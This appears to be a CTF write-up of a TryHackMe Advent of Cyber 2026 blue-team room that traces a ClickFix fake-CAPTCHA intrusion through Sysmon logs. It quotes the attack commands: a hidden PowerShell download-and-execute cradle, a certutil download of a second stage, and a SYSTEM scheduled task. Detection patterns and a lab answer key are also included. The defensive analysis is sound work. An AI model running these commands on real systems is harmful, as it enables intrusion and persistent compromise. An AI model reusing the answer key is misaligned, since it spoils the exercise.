---
event: TryHackMe Advent of Cyber 2026
day: 18
room: Living Off the Land
category: Blue Team
status: done
points:
date: 2026-12-19
tags:
  - ctf/thm-aoc
  - blue-team
  - lotl
  - lolbins
  - sysmon
  - event-viewer
  - powershell
  - certutil
  - schtasks
  - clickfix
---

# Day 18 · Living Off the Land

> [!info] Challenge
> **TryHackMe Advent of Cyber 2026** · Day 18
> McSkidy pulled a full week of antivirus alerts from the Wareville Power Grid fleet and found **zero** hits for the intrusion. The GET Bandits never dropped custom malware. Every tool they used was already on the machine, signed by Microsoft. The job: follow the attack on `WAREVILLE-DSKTP-007` through Sysmon logs, from the phishing page to the persistence they left behind.
> VM in split screen. Three log files on the Desktop (`task3-logs`, `task4-logs`, `task5-logs`), opened in Event Viewer.

![Room](images/d18-room.png)

### Learning objectives

- Understand what Living Off the Land (LOTL) is and why antivirus misses it
- Follow a ClickFix fake-CAPTCHA attack from the victim's click to code execution
- Read Sysmon Event ID 1, 3 and 11 to rebuild an attack chain
- Spot LOLBins (`powershell.exe`, `certutil.exe`, `schtasks.exe`) being used the wrong way

---

## 1 · What is Living Off the Land?

**Living Off the Land (LOTL)** means attacking with legitimate tools that ship with the operating system, called **LOLBins** (Living Off the Land Binaries), instead of bringing your own malware.

![LOTL](images/d18-task2-lolbas.png)

Why it slips past defences:

| Reason | Effect |
|---|---|
| Binary is **signed by Microsoft** | Looks trusted at a glance |
| Antivirus is **signature-based** | It hunts known-bad files, not known-good tools used badly |
| Same tools admins use daily | Blends into normal admin noise |
| Often fileless | Little or nothing on disk to scan or reverse-engineer |

The question shifts from *"is this file bad?"* to *"is this normal tool being used in an abnormal way?"*

The **LOLBAS project** catalogues Windows binaries with known abuse techniques. GTFOBins is the Linux version.

---

## 2 · From phishing to execution (ClickFix)

Marge Reeves got the town-wide "Winter Paid Leave Program" email with a link to a **Wareville Paid Leave Claim Portal**. The page showed a normal-looking "Verify you are human" checkbox.

![ClickFix](images/d18-clickfix.png)

Clicking it solves nothing. JavaScript silently copies a PowerShell command to the clipboard, then shows "Additional verification required":

1. Press **Windows + R** to open Run
2. Press **Ctrl + V** to paste the "verification code"
3. Press **Enter**

This is **ClickFix**. No exploit, no attachment, nothing for the mail gateway or AV to flag. The victim runs the attacker's command herself. Marge also used the **Administrator** account for daily work, so the payload ran with admin rights ("This task will be created with administrative privileges").

The lab has a replica of the page under **Wareville Rewards** on the Desktop:

![Fake CAPTCHA](images/d18-fake-captcha.png)

![Run dialog](images/d18-run-dialog.png)

### Investigating the PowerShell execution (task3-logs)

`task3-logs.evtx` holds two Sysmon events: Event ID 1 (process creation) and Event ID 3 (network connection).

**Event ID 1, Process Create:**

![PowerShell process](images/d18-powershell-process.png)

| Field | Value |
|---|---|
| UtcTime | `2026-07-23 12:24:33.056` |
| ProcessId | `5624` |
| Image | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` |
| CommandLine | `PowerShell.exe -nop -w hidden -ec aQBFAFgAKAAoAE4A...` |
| User | `WAREVILLE-DSKTP\Administrator` |
| IntegrityLevel | `High` |
| ParentImage | `C:\Windows\explorer.exe` (PID `4544`) |

Red flags in the command line:

- `-w hidden` runs PowerShell with no window, so the user sees nothing
- `-nop` skips the PowerShell profile
- `-ec` (`-EncodedCommand`) hides the real command in Base64

The parent is `explorer.exe`, the process behind the desktop and the Run dialog. On its own that's normal (shortcuts and Run do it all the time). Combined with a hidden, encoded command and no Office program or attachment in the logs, it means the user pasted the command herself.

### Decoding the command

CyberChef recipe: **From Base64**, then **Decode text** with **UTF-16LE (1200)**. PowerShell encodes `-ec` commands as UTF-16LE, which is why the Base64 is full of `A`s.

![Decoded](images/d18-powershell-decoded.png)

```powershell
IEX (New-Object Net.WebClient).DownloadString('hxxp://179[.]197[.]236[.]7/update.ps1')
```

`DownloadString` fetches the script as text, and `IEX` (`Invoke-Expression`) runs it straight from memory. `update.ps1` never touches the disk, so file-scanning AV has nothing to catch.

**Event ID 3, Network connection:**

![PowerShell network](images/d18-powershell-network.png)

| Field | Value |
|---|---|
| ProcessId / Image | `5624` / `powershell.exe` (same process as above) |
| Source | `10.82.79.212:49697` |
| Destination | `179.197.236.7:80` (`srv1849555.hstgr.cloud`), http |

Same PID 5624 in both events ties the network connection to the encoded PowerShell. The download went through.

![Task 3 answers](images/d18-task3-answers.png)

---

## 3 · Downloading the malicious executable (certutil)

`update.ps1` has one job: fetch the second stage. It uses another LOLBin, `certutil.exe`, a certificate tool that can also download any file over HTTP(S) with `-urlcache`.

![Task 4 intro](images/d18-task4-intro.png)

Other Windows tools that can download files the same way:

| LOLBin | Normal use |
|---|---|
| `bitsadmin.exe` | Background transfers (Windows Update) |
| `curl.exe` | Built-in download tool |
| `mshta.exe` | Runs HTML application files, can fetch and run content from a URL |

### task4-logs: three events, one story

![certutil events](images/d18-certutil-events.png)

**Event ID 1, Process Create** (`12:24:34.171`):

```text
Image:             C:\Windows\System32\certutil.exe   (PID 5764)
CommandLine:       "C:\Windows\system32\certutil.exe" -urlcache -split -f http://179.197.236.7/stage2.exe C:\Windows\stage2.exe
User:              WAREVILLE-DSKTP\Administrator
ParentImage:       C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe   (PID 5624)
ParentCommandLine: PowerShell.exe -nop -w hidden -ec aQBFAFgA...
```

| Flag | Meaning |
|---|---|
| `-urlcache` | Use certutil's URL cache feature, here to fetch a remote file |
| `-split` | Write the downloaded content out to a file |
| `-f` | Force, overwrite if the file exists |

The parent is PID **5624**, the same hidden PowerShell from Task 3. That links the two stages.

**Event ID 3, Network connection** (`12:24:34.469`): PID 5764 `certutil.exe` → `179.197.236.7:80` (`srv1849555.hstgr.cloud`). Same attacker server.

**Event ID 11, File created** (`12:24:42.121`):

![File created](images/d18-certutil-filecreate.png)

```text
Image:          C:\Windows\system32\certutil.exe
TargetFilename: C:\Windows\stage2.exe
```

`C:\Windows\` is picked on purpose. Real system files live there, so `stage2.exe` looks like it belongs.

A certificate tool calling an unknown outside IP, instead of a company or Microsoft server, is what turns normal certutil use into an attack.

![Task 4 answers](images/d18-task4-answers.png)

---

## 4 · Keeping access (schtasks)

With `stage2.exe` staged, the bandits need it to survive a reboot or a cleanup. That's **persistence**, done with a scheduled task: another everyday admin tool.

![task5-logs](images/d18-task5-logs.png)

`task5-logs.evtx` has **2,563** events. Filter Current Log → Event ID `1` cuts it down, then look for the process that creates tasks.

> [!tip]
> **Find...** in the Actions pane (search for `schtasks`) is faster than scrolling. I first scrolled past noise like `DllHost.exe` (COM Surrogate) and `amazon-ssm-agent.exe`, which are normal system processes on this cloud VM.

![schtasks event](images/d18-schtasks-event.png)

```text
UtcTime:     2026-07-23 12:24:42.648
Image:       C:\Windows\System32\schtasks.exe   (PID 560)
CommandLine: "C:\Windows\system32\schtasks.exe" /create /sc onlogon /tn WindowsUpdateCheck /tr C:\Windows\stage2.exe /ru SYSTEM /f
ParentImage: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe   (PID 5624)
```

| Switch | Meaning |
|---|---|
| `/create` | Make a new task |
| `/sc onlogon` | Run every time a user logs on |
| `/tn WindowsUpdateCheck` | Task name. Boring and official, blends in with real Windows Update tasks |
| `/tr C:\Windows\stage2.exe` | What to run: the file certutil just downloaded |
| `/ru SYSTEM` | Run as SYSTEM, the most powerful account on Windows |
| `/f` | Force, overwrite an existing task with the same name |

Once again the parent is PID 5624, the encoded PowerShell. One pasted command led to everything.

![Task 5 answers](images/d18-task5-answers.png)

---

## 5 · Full attack chain

![Attack chain](images/d18-attack-chain.png)

| Time (UTC) | Step | LOLBin | Sysmon evidence |
|---|---|---|---|
| 12:24:33 | Victim pastes command from fake CAPTCHA | `explorer.exe` → `powershell.exe` | ID 1, `-nop -w hidden -ec` |
| 12:24:33 | `update.ps1` downloaded and run in memory | `powershell.exe` (`IEX`) | ID 3 → `179.197.236.7:80` |
| 12:24:34 | `stage2.exe` downloaded | `certutil.exe -urlcache -split -f` | ID 1, ID 3 |
| 12:24:42 | `stage2.exe` written to `C:\Windows\` | `certutil.exe` | ID 11 |
| 12:24:42 | Persistence as SYSTEM on every logon | `schtasks.exe /create` | ID 1 |

Nine seconds from paste to persistence, and not one antivirus alert.

---

## ✅ Answers

| Question | Answer |
|---|---|
| Project that catalogues Windows LOLBins and their abuse techniques | `LOLBAS` |
| Parent process of `powershell.exe` in the Sysmon log | `explorer.exe` |
| URL the decoded script downloads from | `http://179.197.236.7/update.ps1` |
| PowerShell command used to run the downloaded script in memory | `IEX` (`Invoke-Expression`) |
| certutil flag combination abused to download a file | `-urlcache -split -f` |
| Where the file is written to disk | `C:\Windows\stage2.exe` |
| Native Windows utility used for persistence | `schtasks.exe` |
| User context the scheduled task runs as | `SYSTEM` |

---

## 💡 Lessons

> [!tip]- Click to expand
> - A signed Microsoft binary is not proof of innocence. Judge the **command line, parent process and destination**, not the process name.
> - `ParentProcessId` is the thread that ties a chain together. Here PID 5624 (hidden PowerShell) spawned certutil **and** schtasks.
> - Sysmon IDs worth knowing by heart: **1** process create, **3** network connection, **11** file created.
> - `-ec` Base64 decodes with CyberChef: From Base64 → Decode text (UTF-16LE). Lots of `A`s in the Base64 is the giveaway for UTF-16LE.
> - In a busy log (2,563 events), filter by Event ID first, then **Find**, instead of scrolling.
>
> **SOC angle**
> - IOCs: `179.197.236.7` / `srv1849555.hstgr.cloud`, `update.ps1`, `C:\Windows\stage2.exe`, scheduled task `WindowsUpdateCheck`, lure domain `wareville-rewards.net`.
> - Detection ideas: `powershell.exe` with `-enc`/`-ec` + `-w hidden`; `explorer.exe` spawning PowerShell with an encoded command; `certutil.exe` with `-urlcache` or any network connection; `schtasks.exe /create` with `/ru SYSTEM` pointing at an `.exe` outside Program Files; new `.exe` files written to `C:\Windows\` by anything other than installers.
> - Response: isolate the host, delete the `WindowsUpdateCheck` task (`schtasks /delete /tn WindowsUpdateCheck /f`), remove `stage2.exe`, block the IP and domain, then hunt other hosts for the same task name and connections to that IP.
> - Prevention: no daily work on admin accounts, user training on "paste this into Run" pages, and policies that block or alert on the Run dialog launching PowerShell.
> - This is why the Pyramid of Pain puts **behaviours (TTPs)** at the top: the attacker can change the IP and file hash in seconds, but not the habit of abusing certutil and schtasks.
